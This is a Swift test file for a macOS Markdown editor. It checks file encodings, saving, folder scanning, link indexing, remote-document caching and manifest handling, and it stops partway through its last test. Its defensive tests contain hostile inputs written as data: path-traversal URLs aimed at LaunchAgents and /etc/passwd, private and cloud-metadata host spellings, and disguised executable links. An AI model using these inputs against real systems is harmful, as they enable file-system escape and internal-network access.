import AppKit
import Foundation
import Network
import Testing
@testable import Hashtag

/// A fresh temporary folder per test, removed afterwards.
private struct TempDir: ~Copyable {
    let url: URL
    init() throws {
        url = FileManager.default.temporaryDirectory.appending(path: "hashtag-tests-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
    }
    func file(_ name: String, _ text: String) throws -> URL {
        let file = url.appending(path: name)
        try FileManager.default.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
        try text.write(to: file, atomically: true, encoding: .utf8)
        return file
    }
    deinit { try? FileManager.default.removeItem(at: url) }
}

@Suite struct ReadingFiles {
    @Test func utf8() throws {
        let dir = try TempDir()
        let loaded = try LoadedFile.read(try dir.file("a.md", "# Café ✓"))
        #expect(loaded.text == "# Café ✓")
        #expect(loaded.encoding == .utf8)
    }

    @Test func utf16WithByteOrderMark() throws {
        let dir = try TempDir()
        let url = dir.url.appending(path: "b.md")
        try "# Grüße".write(to: url, atomically: true, encoding: .utf16)
        let loaded = try LoadedFile.read(url)
        #expect(loaded.text == "# Grüße")
        #expect(loaded.encoding == .utf16 || loaded.encoding == .utf16LittleEndian || loaded.encoding == .utf16BigEndian)
    }

    @Test func legacyWindows1252() throws {
        let dir = try TempDir()
        let url = dir.url.appending(path: "c.md")
        try Data([0x23, 0x20, 0x63, 0x61, 0x66, 0xE9, 0x20, 0x93, 0x71, 0x94]).write(to: url)  // # café “q”
        let loaded = try LoadedFile.read(url)
        #expect(loaded.text == "# café \u{201C}q\u{201D}")
        #expect(loaded.encoding == .windowsCP1252)
    }

    @Test func refusesBinary() throws {
        let dir = try TempDir()
        let url = dir.url.appending(path: "image.md")
        try Data([0x89, 0x50, 0x4E, 0x47, 0x00, 0x00, 0x01]).write(to: url)
        #expect(throws: LoadedFile.Failure.self) { try LoadedFile.read(url) }
    }
}

@Suite struct Saving {
    @Test func writesThroughSymlinks() throws {
        let dir = try TempDir()
        let target = try dir.file("AGENTS.md", "# Agents\n")
        let link = dir.url.appending(path: "CLAUDE.md")
        try FileManager.default.createSymbolicLink(at: link, withDestinationURL: target)

        let ws = Workspace(root: nil, file: nil)
        #expect(ws.open(link))
        ws.userEdited("# Agents\n\nEdited.\n")
        #expect(ws.isDirty)
        #expect(ws.save())
        #expect(!ws.isDirty)

        let attrs = try FileManager.default.attributesOfItem(atPath: link.path)
        #expect(attrs[.type] as? FileAttributeType == .typeSymbolicLink)
        #expect(try String(contentsOf: target, encoding: .utf8) == "# Agents\n\nEdited.\n")
        ws.close()
    }

    @Test func keepsTheFilesEncoding() throws {
        let dir = try TempDir()
        let url = dir.url.appending(path: "old.md")
        try Data([0x63, 0x61, 0x66, 0xE9, 0x0A]).write(to: url)  // café in Windows-1252
        let ws = Workspace(root: nil, file: nil)
        #expect(ws.open(url))
        ws.userEdited("café au lait\n")
        #expect(ws.save())
        #expect(try Data(contentsOf: url) == Data("café au lait\n".data(using: .windowsCP1252)!))
        ws.close()
    }

    @Test func failedOpenLeavesHistoryAlone() throws {
        let dir = try TempDir()
        let a = try dir.file("a.md", "# A")
        let ws = Workspace(root: nil, file: nil)
        #expect(ws.open(a))
        #expect(!ws.open(dir.url.appending(path: "missing.md")))
        #expect(ws.backStack.isEmpty)
        #expect(ws.notice != nil)
        ws.close()
    }
}

@Suite struct PathsAndFolders {
    @Test func samePathIgnoresTrailingSlashAndPrivatePrefix() {
        #expect(Paths.same(URL(filePath: "/tmp/x/"))(URL(filePath: "/private/tmp/x")))
        #expect(!Paths.same(URL(filePath: "/tmp/x"))(URL(filePath: "/tmp/xy")))
    }

    @Test func scanFindsMarkdownAndSkipsGeneratedFolders() throws {
        let dir = try TempDir()
        _ = try dir.file("README.md", "#")
        _ = try dir.file("guides/intro.md", "#")
        _ = try dir.file("node_modules/pkg/README.md", "#")
        _ = try dir.file("notes.txt", "not markdown")
        let (nodes, truncated, _) = FileNode.scan(dir.url)
        let names = FileNode.flatten(nodes).map(\.lastPathComponent).sorted()
        #expect(names == ["README.md", "intro.md"])
        #expect(!truncated)
    }

    @Test func scanSkipsFoldersMarkedAsGenerated() throws {
        let dir = try TempDir()
        _ = try dir.file("README.md", "#")
        _ = try dir.file("target/CACHEDIR.TAG", "Signature: 8a477f597d28d172789f06886806bc55")
        _ = try dir.file("target/doc/crate.md", "#")
        _ = try dir.file("tools/env/pyvenv.cfg", "home = /usr/bin")
        _ = try dir.file("tools/env/lib/pkg/README.md", "#")
        _ = try dir.file("tools/notes.md", "#")
        _ = try dir.file("app/__pycache__/x.md", "#")
        let (nodes, _, generated) = FileNode.scan(dir.url)
        let names = FileNode.flatten(nodes).map(\.lastPathComponent).sorted()
        #expect(names == ["README.md", "notes.md"])
        #expect(generated == ["target", "tools/env"])
    }

    @Test func linksOnlyOpenPlainDocuments() throws {
        for path in ["/tmp/photo.png", "/tmp/paper.pdf", "/tmp/notes.txt", "/tmp/clip.mov", "/tmp/data.csv", "/tmp/report.docx"] {
            #expect(Workspace.opensFromLink(URL(filePath: path)), "\(path)")
        }
        // Programs, installers, profiles, server and shortcut files, and anything unknown.
        for path in ["/tmp/setup.command", "/Applications/Safari.app", "/tmp/a.pkg", "/tmp/a.dmg", "/tmp/a.mobileconfig",
                     "/tmp/a.inetloc", "/tmp/a.webloc", "/tmp/a.terminal", "/tmp/a.workflow", "/tmp/a.scpt", "/tmp/a.jar",
                     "/tmp/a.svg", "/tmp/a.html", "/tmp/a.unknownthing", "/bin/ls", "/tmp/a.xml", "/tmp/a.docm", "/tmp/a.zip"] {
            #expect(!Workspace.opensFromLink(URL(filePath: path)), "\(path)")
        }
    }

    @Test func linksAreJudgedByWhatTheyPointTo() throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appending(path: "hashtag-links-\(UUID().uuidString)").resolvingSymlinksInPath()
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }
        let picture = dir.appending(path: "real.png"), program = dir.appending(path: "run.terminal")
        try Data([0x89, 0x50]).write(to: picture)
        try Data("x".utf8).write(to: program)

        // A plain picture opens, and a symlink to it opens the picture itself.
        #expect(Workspace.fileToOpen(forLink: picture) == picture)
        let good = dir.appending(path: "good.png")
        try fm.createSymbolicLink(at: good, withDestinationURL: picture)
        #expect(Workspace.fileToOpen(forLink: good)?.path == picture.path)

        // A symlink named like a picture that points at something else is refused, through one link or two.
        let bad = dir.appending(path: "photo.png"), chained = dir.appending(path: "chained.pdf")
        try fm.createSymbolicLink(at: bad, withDestinationURL: program)
        try fm.createSymbolicLink(at: chained, withDestinationURL: bad)
        #expect(Workspace.fileToOpen(forLink: bad) == nil)
        #expect(Workspace.fileToOpen(forLink: chained) == nil)

        // So is a Finder alias, whatever it is called and whatever it points to.
        let alias = dir.appending(path: "alias.png")
        try URL.writeBookmarkData(try program.bookmarkData(options: .suitableForBookmarkFile), to: alias)
        #expect(Workspace.fileToOpen(forLink: alias) == nil)

        // A folder dressed as a picture, a missing file and a dangling link: nothing to open.
        let folder = dir.appending(path: "folder.png")
        try fm.createDirectory(at: folder, withIntermediateDirectories: true)
        let dangling = dir.appending(path: "gone.png")
        try fm.createSymbolicLink(at: dangling, withDestinationURL: dir.appending(path: "nothing.png"))
        #expect(Workspace.fileToOpen(forLink: folder) == nil)
        #expect(Workspace.fileToOpen(forLink: dir.appending(path: "missing.png")) == nil)
        #expect(Workspace.fileToOpen(forLink: dangling) == nil)

        // Text and source files are for the text editor, whatever their permissions; a web page,
        // a program and a shortcut are not, and a symlink is judged by its target here too.
        func make(_ name: String, _ data: Data, mode: Int = 0o644) throws -> URL {
            let file = dir.appending(path: name)
            try data.write(to: file)
            try fm.setAttributes([.posixPermissions: mode], ofItemAtPath: file.path)
            return file
        }
        let text = Data("let x = 1\n".utf8), binary = Data([0xCF, 0xFA, 0xED, 0xFE, 0, 0, 0, 1])
        for (name, mode) in [("main.swift", 0o644), ("deploy.sh", 0o755), ("tool.py", 0o644), ("LICENSE", 0o644), ("Makefile", 0o644),
                             ("notes.weirdext", 0o644), ("empty", 0o644), ("config.xml", 0o644), ("go.command", 0o755),
                             // A profile is XML: shown as text it installs nothing.
                             ("a.mobileconfig", 0o644)] {
            let file = try make(name, name == "empty" ? Data() : text, mode: mode)
            #expect(Workspace.textFileToOpen(forLink: file) == file, "\(name)")
            #expect(Workspace.fileToOpen(forLink: file) == nil, "\(name) must not go to its own app")
        }
        for name in ["page.html", "page.htm", "tool", "a.inetloc", "a.webloc", "a.terminal", "a.zip", "a.app", "a.pkg"] {
            let file = try make(name, name == "tool" ? binary : text)
            #expect(Workspace.textFileToOpen(forLink: file) == nil, "\(name)")
            #expect(Workspace.fileToOpen(forLink: file) == nil, "\(name)")
        }
        let disguised = dir.appending(path: "readme.txt")
        try fm.createSymbolicLink(at: disguised, withDestinationURL: dir.appending(path: "a.inetloc"))
        #expect(Workspace.textFileToOpen(forLink: disguised) == nil)
        #expect(Workspace.fileToOpen(forLink: disguised) == nil)
        #expect(Workspace.textFileToOpen(forLink: folder) == nil)
        #expect(Workspace.textFileToOpen(forLink: alias) == nil)

        // An executable picture is refused too.
        let exec = dir.appending(path: "exec.png")
        try Data("#!/bin/sh\n".utf8).write(to: exec)
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: exec.path)
        #expect(Workspace.fileToOpen(forLink: exec) == nil)
    }
}

@Suite struct Highlighter {
    @Test func countsBlockMarkers() {
        #expect(MarkdownHighlighter.blockMarkers("# Hi\n\ntext") == 0)
        #expect(MarkdownHighlighter.blockMarkers("```swift\nlet x\n```\n") == 2)
        #expect(MarkdownHighlighter.blockMarkers("---\ntitle: x\n---\n$$x$$") == 4)
    }
}

// MARK: Folder index

@Test func indexReadsFrontMatterHeadingsAndLinks() {
    let text = """
    ---
    title: "My Notes"
    tags:
      - Ideas
      - "#draft"
    ---
    # Heading One
    See [two](two.md#part-b) and ![pic](img/a.png).
    `[not](a-link.md)`
    ```
    [also not](code.md)
    ```
    ## Part *B*
    [^1]: A footnote, not a link.
    [ref]: ../ref.md
    """
    let f = FolderIndex.parse(text, url: URL(filePath: "/tmp/x/one.md"))
    #expect(f.title == "My Notes")
    #expect(f.tags == ["Ideas", "draft"])
    #expect(f.headings.map(\.slug) == ["heading-one", "part-b"])
    #expect(f.links.map(\.target) == ["two.md#part-b", "img/a.png", "../ref.md"])
    #expect(f.links[1].isImage)
}

@Test func indexInlineTagsAndSlugRepeats() {
    #expect(FolderIndex.parseFrontMatter(["tags: [a, b, A]"]).tags == ["a", "b"])
    #expect(FolderIndex.parseFrontMatter(["keywords: one two"]).tags == ["one", "two"])
    var s = Slugger()
    #expect([s.slug("Intro"), s.slug("Intro"), s.slug("What's new?"), s.slug("snake_case")]
            == ["intro", "intro-1", "whats-new", "snake_case"])
}

@Test func indexFindsBrokenLinks() throws {
    let dir = FileManager.default.temporaryDirectory.appending(path: "hashtag-index-\(UUID().uuidString)")
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    try "# A\n[ok](b.md#bee) [bad anchor](b.md#nope) [gone](c.md) [web](https://x.com) [self](#a)"
        .write(to: dir.appending(path: "a.md"), atomically: true, encoding: .utf8)
    try "# Bee".write(to: dir.appending(path: "b.md"), atomically: true, encoding: .utf8)
    let urls = [dir.appending(path: "a.md"), dir.appending(path: "b.md")]
    let index = FolderIndex(files: try urls.map(FolderIndex.index))
    let problems = index.problems()
    #expect(problems.map(\.target).sorted() == ["b.md#nope", "c.md"])
    #expect(index.outgoing(index.files[0]).count == 1)
}

@Test func fuzzyPrefersWordStartsAndRuns() {
    #expect(Fuzzy.score("flow", "Welcome") == nil)
    #expect(Fuzzy.score("", "anything") == 0)
    let start = Fuzzy.score("qf", "Quadratic formula")!
    let middle = Fuzzy.score("qf", "aquafaba")!
    #expect(start > middle)
    #expect(Fuzzy.score("math", "Math")! > Fuzzy.score("math", "A matrix with headings")  ?? .min)
}

// MARK: Remote documents

@Test func remoteRawURLs() {
    func raw(_ s: String) -> String { RemoteDocs.rawURL(for: URL(string: s)!).absoluteString }
    #expect(raw("https://github.com/o/r/blob/main/docs/a.md") == "https://raw.githubusercontent.com/o/r/main/docs/a.md")
    #expect(raw("https://github.com/o/r") == "https://raw.githubusercontent.com/o/r/HEAD/README.md")
    #expect(raw("https://github.com/o/r/tree/dev") == "https://raw.githubusercontent.com/o/r/dev/README.md")
    #expect(raw("https://gist.github.com/u/abc123") == "https://gist.githubusercontent.com/u/abc123/raw")
    #expect(raw("https://gitlab.com/g/p/-/blob/main/x.md") == "https://gitlab.com/g/p/-/raw/main/x.md")
    #expect(raw("https://example.com/notes.md") == "https://example.com/notes.md")
}

@Test func remoteCachePathsRoundTrip() throws {
    let remote = URL(string: "https://raw.githubusercontent.com/o/r/main/docs/My%20Notes.md")!
    let local = try #require(RemoteDocs.localURL(for: remote))
    #expect(local.path.hasSuffix("Remote/raw.githubusercontent.com/o/r/main/docs/My Notes.md"))
    #expect(RemoteDocs.remoteURL(forLocal: local) == remote)
    #expect(RemoteDocs.remoteURL(forLocal: URL(filePath: "/Users/x/a.md")) == nil)
    // Different ?queries are different files.
    let a = RemoteDocs.localURL(for: URL(string: "https://x.com/doc.md?v=1")!)
    let b = RemoteDocs.localURL(for: URL(string: "https://x.com/doc.md?v=2")!)
    #expect(a != nil && a != b)
}

@Test func remoteCachePathsCannotEscape() {
    let root = RemoteDocs.cacheRoot.standardizedFileURL.path + "/"
    let hostile = [
        "https://x.com/..%2F..%2F..%2F..%2FLibrary/LaunchAgents/evil.plist",
        "https://x.com/a/..%2f..%2f..%2f..%2f..%2fetc/passwd",
        "https://x.com/%2e%2e/%2e%2e/%2e%2e/secret.md",
        "https://x.com/a%2F..%2F..%2F..%2Fb.md",
        "https://x.com/a%5C..%5C..%5Cb.md",
        "https://x.com/.ssh/config",
        "https://x.com/a/.hidden.md",
        "https://x.com/a%00b.md",
    ]
    for link in hostile {
        guard let url = URL(string: link) else { continue }
        if let local = RemoteDocs.localURL(for: url) {
            #expect(local.standardizedFileURL.path.hasPrefix(root), "\(link) → \(local.path)")
            #expect(!local.path.contains("/."), "\(link) → \(local.path)")
        }
    }
    // An escape four levels deep, written with encoded slashes, is refused outright.
    #expect(RemoteDocs.localURL(for: URL(string: "https://x.com/..%2F..%2F..%2F..%2FLibrary/LaunchAgents/evil.plist")!) == nil)
    // A plain ../ is normalised by URL itself and stays inside.
    if let dotted = RemoteDocs.localURL(for: URL(string: "https://x.com/../../etc/passwd")!) {
        #expect(dotted.standardizedFileURL.path.hasPrefix(root))
    }
}

@Test func remoteOnlyFetchesFromPublicHTTPS() {
    for host in ["localhost", "127.0.0.1", "10.0.0.5", "192.168.1.1", "172.16.0.9", "169.254.169.254", "100.100.1.1",
                 "printer.local", "fileserver", "[::1]", "fd00::1", "0x7f000001", "2130706433", "0.0.0.0",
                 // The same places spelled other ways.
                 "127.1", "0x7f.0.0.1", "0177.0.0.1", "localhost.", "LOCALHOST", "::ffff:10.0.0.1", "[::ffff:127.0.0.1]",
                 "fe80::1", "192.168.1.1.", "100.64.0.1", "198.18.0.1", "224.0.0.1", "[fc00::1]", "::"] {
        #expect(!RemoteDocs.isPublicHost(host), "\(host)")
    }
    for host in ["github.com", "raw.githubusercontent.com", "8.8.8.8", "172.32.0.1", "example.co.uk", "2606:4700::1111", "github.com."] {
        #expect(RemoteDocs.isPublicHost(host), "\(host)")
    }
    #expect(throws: (any Error).self) { try RemoteDocs.check(URL(string: "http://github.com/a.md")!) }
    #expect(throws: (any Error).self) { try RemoteDocs.check(URL(string: "https://localhost:8080/a.md")!) }
    #expect(throws: (any Error).self) { try RemoteDocs.check(URL(string: "file:///etc/passwd")!) }
    #expect(throws: Never.self) { try RemoteDocs.check(URL(string: "https://github.com/a.md")!) }
}

@Test func specialAndHugeFilesAreRefused() throws {
    #expect(throws: (any Error).self) { try LoadedFile.read(URL(filePath: "/dev/zero")) }
    #expect(throws: (any Error).self) { try LoadedFile.read(URL(filePath: "/dev/null")) }
    #expect(!LoadedFile.isReadable(URL(filePath: "/dev/zero")))
    #expect(LoadedFile.readStart(URL(filePath: "/dev/zero")) == nil)
    #expect(throws: (any Error).self) { try FolderIndex.index(URL(filePath: "/etc/hosts")) }
}

// MARK: Index parser edge cases

private func parsed(_ text: String) -> IndexedFile { FolderIndex.parse(text, url: URL(filePath: "/tmp/x/one.md")) }

@Test func indexSeesLinksInNestedLists() {
    let f = parsed("- top [a](a.md)\n    - nested [b](b.md)\n\t- tabbed [c](c.md)\n\n    - after a gap [d](d.md)\n")
    #expect(f.links.map(\.target) == ["a.md", "b.md", "c.md", "d.md"])
    // Real indented code is still skipped.
    #expect(parsed("Text\n\n    [code](x.md)\n    [more](y.md)\n\nBack [z](z.md)").links.map(\.target) == ["z.md"])
}

@Test func indexTracksFenceLengthAndCharacter() {
    let text = "````md\n```\n[inside](a.md)\n```\n[still inside](b.md)\n````\n[outside](c.md)\n~~~\n```\n[tilde](d.md)\n~~~\n[end](e.md)"
    #expect(parsed(text).links.map(\.target) == ["c.md", "e.md"])
    // Inline triple backticks on one line don't open a fence.
    #expect(parsed("``` not a fence ``` [x](x.md)\n[y](y.md)").links.map(\.target) == ["x.md", "y.md"])
}

@Test func indexFindsEveryKindOfHeadingAndAnchor() {
    let text = """
    Title Line
    ==========
    Sub Line
    --------
    > ## In A Quote
    - ### In A List
       ## Indented Three
    ## Closed ##
    <a id="custom-anchor"></a>
    <h2 id="Html-Heading">Html</h2>
    <a name="old-style"></a>
    """
    let f = parsed(text)
    #expect(f.headings.map(\.slug) == ["title-line", "sub-line", "in-a-quote", "in-a-list", "indented-three", "closed"])
    #expect(f.headings.map(\.level) == [1, 2, 2, 3, 2, 2])
    #expect(f.title == "Title Line")
    for anchor in ["custom-anchor", "Html-Heading", "old-style", "in-a-quote"] { #expect(f.hasAnchor(anchor), "\(anchor)") }
    #expect(!f.hasAnchor("nope"))
    // A list item followed by --- is a rule, not a heading.
    #expect(parsed("- item\n---\n").headings.isEmpty)
}

@Test func indexHandlesWindowsLineEndingsAndOddLinks() {
    let crlf = parsed("---\r\ntitle: Windows\r\ntags: [a, b]\r\n---\r\n# Heading\r\n[x](x.md)\r\n")
    #expect(crlf.title == "Windows")
    #expect(crlf.tags == ["a", "b"])
    #expect(crlf.headings.map(\.slug) == ["heading"])
    #expect(crlf.links.map(\.line) == [6])
    // "[WARNING]: Do not run" is prose, not a reference link; a real reference still counts.
    let refs = parsed("[WARNING]: Do not run this\n[ok]: target.md \"Title\"\n[bare]: <with space.md>")
    #expect(refs.links.map(\.target) == ["target.md", "with space.md"])
    // Protocol-relative addresses are web links.
    #expect(FolderIndex.resolve("//cdn.example.com/a.png", from: URL(filePath: "/tmp/a.md")) == nil)
    #expect(FolderIndex.resolve("img/a.png", from: URL(filePath: "/tmp/a.md"))?.url.path == "/tmp/img/a.png")
}

@Test func indexSlugsMatchTheRenderer() {
    let f = parsed("# ![logo](a.png) Hello\n## Tom &amp; Jerry\n## A -- B\n## [Linked](x.md) title\n## `code` here")
    #expect(f.headings.map(\.slug) == ["hello", "tom--jerry", "a--b", "linked-title", "code-here"])
}

@Test func indexSkipsVeryLongLinesQuickly() {
    let long = String(repeating: "[a](", count: 30_000)
    let clock = ContinuousClock()
    let took = clock.measure { _ = parsed("# Title\n\(long)\n[after](b.md)\n" + String(repeating: "# ", count: 30_000)) }
    #expect(took < .seconds(1))
    #expect(parsed("\(long)\n[after](b.md)").links.map(\.target) == ["b.md"])
}

/// Lines just under the length limit, so every pattern does run on them.
@Test func indexHandlesLinesFullOfBracketsQuickly() {
    for piece in ["[a](", "[[", "![", "](", "[a][", "<a href=\"", "#tag #", "[^", "[a](<", "<a ", "<p id"] {
        let line = String(repeating: piece, count: 9_900 / piece.count)
        #expect(line.count < FolderIndex.lineLimit)
        let text = "# Title\n" + String(repeating: line + "\n", count: 150) + "[after](b.md)\n"
        let clock = ContinuousClock()
        var links: [String] = []
        let took = clock.measure { links = parsed(text).links.map(\.target) }
        // (Well under a second here. The slow patterns this guards against took 20 s and more,
        // so the limit leaves room for a slow or busy machine.)
        #expect(took < .seconds(10), "\(piece) took \(took)")
        #expect(links.last == "b.md", "\(piece)")
    }
}

@Test func indexReadsAddressesWithBrackets() {
    #expect(parsed("[x](notes_(old).md) and [y](<my file (1).md>) and [z](a.md \"Title (x)\")").links.map(\.target)
            == ["notes_(old).md", "my file (1).md", "a.md"])
    #expect(parsed("[x](https://en.wikipedia.org/wiki/Markdown_(disambiguation)) then [y](b.md)").links.map(\.target).last == "b.md")
}

@Test func indexReusesUnchangedFiles() async throws {
    let dir = FileManager.default.temporaryDirectory.appending(path: "hashtag-inc-\(UUID().uuidString)")
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    let a = dir.appending(path: "a.md"), b = dir.appending(path: "b.md")
    try "---\ntags: [x]\n---\n# A".write(to: a, atomically: true, encoding: .utf8)
    try "# B".write(to: b, atomically: true, encoding: .utf8)
    let first = await FolderIndex.build([a, b])
    #expect(first.files.count == 2 && first.tags.map(\.tag) == ["x"])
    // Nothing changed: the very same index comes back.
    let second = await FolderIndex.build([a, b], previous: first)
    #expect(second.generation == first.generation)
    try "# B changed, and longer".write(to: b, atomically: true, encoding: .utf8)
    let third = await FolderIndex.build([a, b], previous: second)
    #expect(third.generation == first.generation + 1)
    #expect(third.file(b)?.title == "B changed, and longer")
    let fourth = await FolderIndex.build([a], previous: third)
    #expect(fourth.files.count == 1 && fourth.generation > third.generation)
}

// These write to the (temporary) download cache and clear it, so they run one at a time.
@Suite(.serialized) struct Downloads {
    @Test func editedDownloadsAreNeverWrittenOver() throws {
        // A made-up host: nothing is fetched, and the files go when the test ends.
        let source = URL(string: "https://hashtag-tests.invalid/\(UUID().uuidString)/notes.md")!
        let local = try #require(RemoteDocs.localURL(for: source))
        defer { try? FileManager.default.removeItem(at: local.deletingLastPathComponent()); RemoteManifest.shared.dropMissing() }
        #expect(try !RemoteDocs.store(Data("# One".utf8), at: local, source: source).keptEdits)
        #expect(!RemoteDocs.isEdited(local))
        #expect(RemoteDocs.remoteURL(forLocal: local) == source)
        // An unchanged copy is replaced by a newer download.
        #expect(try !RemoteDocs.store(Data("# Two".utf8), at: local, source: source).keptEdits)
        #expect(try String(contentsOf: local, encoding: .utf8) == "# Two")
        // Saved the way the app saves (a new file moved into place, which drops anything attached to the old one).
        try "# Two, with my notes".write(to: local, atomically: true, encoding: .utf8)
        #expect(RemoteDocs.isEdited(local))
        // Same length, same text put back: only the date differs, and the digest settles it.
        try "# Two".write(to: local, atomically: true, encoding: .utf8)
        #expect(!RemoteDocs.isEdited(local))
        try "# 2wo".write(to: local, atomically: true, encoding: .utf8)
        #expect(RemoteDocs.isEdited(local), "an edit that keeps the size is still an edit")
        try "# Two, with my notes".write(to: local, atomically: true, encoding: .utf8)
        #expect(try RemoteDocs.store(Data("# Three".utf8), at: local, source: source).keptEdits)
        #expect(try String(contentsOf: local, encoding: .utf8) == "# Two, with my notes")
    }

    @Test func downloadsWithNoRecordCountAsEdited() async throws {
        let fm = FileManager.default
        let base = "https://hashtag-tests.invalid/\(UUID().uuidString)"
        let source = URL(string: "\(base)/old.md")!, picture = URL(string: "\(base)/pic.png")!
        let local = try #require(RemoteDocs.localURL(for: source)), image = try #require(RemoteDocs.localURL(for: picture))
        defer { try? fm.removeItem(at: local.deletingLastPathComponent()); RemoteManifest.shared.dropMissing() }
        // A document in the cache that the manifest knows nothing about (cached by an earlier build).
        try fm.createDirectory(at: local.deletingLastPathComponent(), withIntermediateDirectories: true)
        try "# Mine, perhaps".write(to: local, atomically: true, encoding: .utf8)
        try Data([1, 2, 3]).write(to: image)
        #expect(RemoteDocs.isEdited(local))
        #expect(!RemoteDocs.isEdited(image), "pictures are never treated as edited")
        #expect(await RemoteDocs.editedCopies().contains { $0.resolvingSymlinksInPath().path == local.resolvingSymlinksInPath().path })
        // A different download doesn't replace it…
        #expect(try RemoteDocs.store(Data("# Server".utf8), at: local, source: source).keptEdits)
        #expect(try String(contentsOf: local, encoding: .utf8) == "# Mine, perhaps")
        #expect(RemoteDocs.isEdited(local))
        #expect(RemoteDocs.remoteURL(forLocal: local) == source)
        // …nor does clearing "everything but edited", nor launch housekeeping a year on.
        await RemoteDocs.clearCache(keepingEdited: true)
        #expect(fm.fileExists(atPath: local.path))
        #expect(!fm.fileExists(atPath: image.path))
        await RemoteDocs.prune(now: Date().addingTimeInterval(400 * 86_400))
        #expect(fm.fileExists(atPath: local.path))
        // The same bytes from the server show it was never edited: from then on it is an ordinary download.
        #expect(try !RemoteDocs.store(Data("# Mine, perhaps".utf8), at: local, source: source).keptEdits)
        #expect(!RemoteDocs.isEdited(local))
        #expect(try !RemoteDocs.store(Data("# Server 2".utf8), at: local, source: source).keptEdits)
        #expect(try String(contentsOf: local, encoding: .utf8) == "# Server 2")
    }
}

@Test func twoCopiesOfTheAppShareOneManifest() throws {
    let fm = FileManager.default
    let dir = fm.temporaryDirectory.appending(path: "hashtag-manifest-\(UUID().uuidString)")
    try fm.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? fm.removeItem(at: dir) }
    let file = dir.appending(path: "Remote.json")
    func record(_ name: String) -> RemoteManifest.Record { .init(source: "https://example.com/\(name)", digest: name, checked: Date(timeIntervalSince1970: 1), opened: nil) }
    // Two objects on one file stand in for two running copies of the app.
    let one = RemoteManifest(file: file), two = RemoteManifest(file: file)
    one.set("a.md", record("a"))
    #expect(two.record("a.md")?.digest == "a")       // first read
    two.set("b.md", record("b"))
    // `one` read the file before `b` existed. Its next change must keep `b`.
    one.set("c.md", record("c"))
    let fresh = RemoteManifest(file: file)
    #expect(fresh.record("a.md") != nil && fresh.record("b.md") != nil && fresh.record("c.md") != nil)
    two.remove(["a.md"])
    one.update("c.md") { $0.digest = "c2" }
    let again = RemoteManifest(file: file)
    #expect(again.record("a.md") == nil && again.record("b.md")?.digest == "b" && again.record("c.md")?.digest == "c2")

    // A change that changes nothing doesn't write the file.
    let before = try #require(try fm.attributesOfItem(atPath: file.path)[.modificationDate] as? Date)
    one.update("c.md") { $0.digest = "c2" }
    one.update("missing.md") { $0.digest = "x" }
    one.remove(["missing.md"])
    one.remove([])
    #expect(try fm.attributesOfItem(atPath: file.path)[.modificationDate] as? Date == before)

    // An unreadable file is set aside, not written over, and work carries on.
    try Data("{ not json".utf8).write(to: file)
    let after = RemoteManifest(file: file)
    #expect(after.record("b.md") == nil)
    #expect(try String(contentsOf: dir.appending(path: "Remote.unreadable.json"), encoding: .utf8) == "{ not json")
    after.set("d.md", record("d"))
    #expect(RemoteManifest(file: file).record("d.md")?.digest == "d")
}

@Test func refusedPicturesAreNotAskedForAgainForADay() throws {
    let target = try #require(RemoteDocs.localURL(for: URL(string: "https://hashtag-tests.invalid/\(UUID().uuidString)/gone.png")!))
    let then = Date(timeIntervalSince1970: 1_000_000)
    #expect(!RemoteDocs.wasRefused(target, now: then))
    RemoteDocs.noteRefused(target, at: then)
    #expect(RemoteDocs.wasRefused(target, now: then.addingTimeInterval(3600)))
    #expect(!RemoteDocs.wasRefused(target, now: then.addingTimeInterval(90_000)))
    // Only a definite answer counts: a missing picture, not a busy server or a refusal of ours.
    #expect(RemoteDocs.Failure.status(404).isTheServersAnswer && RemoteDocs.Failure.tooLarge.isTheServersAnswer)
    #expect(!RemoteDocs.Failure.status(503).isTheServersAnswer && !RemoteDocs.Failure.status(429).isTheServersAnswer)
    #expect(!RemoteDocs.Failure.privateHost("x").isTheServersAnswer)
}

@Test func connectionAddressesAreJudged() {
    for address in ["127.0.0.1", "10.0.0.5", "192.168.1.1", "100.100.1.1", "169.254.1.1", "::1", "fe80::1%en0", "fd00::1",
                    "::ffff:10.0.0.1", "64:ff9b::a00:1", "64:ff9b:1::1", "2001:0:4136:e378:8000:63bf:3fff:fdd2", "::ffff:0:10.0.0.1", "2002:a00:1::1"] {
        #expect(RemoteDocs.isPublicAddress(address) == false, "\(address)")
    }
    for address in ["93.184.216.34", "2606:4700::6810:1798", "64:ff9b::5db8:d822", "2001:4860:4860::8888", "::ffff:93.184.216.34"] {
        #expect(RemoteDocs.isPublicAddress(address) == true, "\(address)")
    }
    #expect(RemoteDocs.isPublicAddress("example.com") == nil)
    #expect(RemoteDocs.isPublicAddress("") == nil)
}

@Test func folderEventsAreSortedIntoRescanReindexAndOther() {
    typealias Event = FolderWatcher.Event
    let known: Set<String> = ["a.md", "docs/b.md"]
    var asked = 0
    func classify(_ events: [Event], gone: Set<String> = []) -> Workspace.FolderChange {
        Workspace.classify(events, rootPath: "/r", generated: ["target", "tools/env"], known: { asked += 1; return known }, exists: { !gone.contains($0) })
    }
    func change(rescan: Bool = false, reindex: Bool = false, other: Bool = false) -> Workspace.FolderChange {
        .init(rescan: rescan, reindex: reindex, other: other)
    }
    // Written in place.
    #expect(classify([Event(path: "/r/a.md", isDirectory: false, structural: false)]) == change(reindex: true))
    #expect(asked == 0, "the tree isn't consulted for a plain write")
    // An atomic save of a file the tree already has: its contents changed, nothing else.
    #expect(classify([Event(path: "/r/docs/b.md", isDirectory: false, structural: true)]) == change(reindex: true))
    // The same event for a new file, a deleted file, or a rename: the tree must be scanned.
    #expect(classify([Event(path: "/r/new.md", isDirectory: false, structural: true)]) == change(rescan: true, reindex: true))
    #expect(classify([Event(path: "/r/a.md", isDirectory: false, structural: true)], gone: ["/r/a.md"]) == change(rescan: true, reindex: true))
    // A folder moved or removed may hold pictures that links point at.
    #expect(classify([Event(path: "/r/docs", isDirectory: true, structural: true)]) == change(rescan: true, other: true))
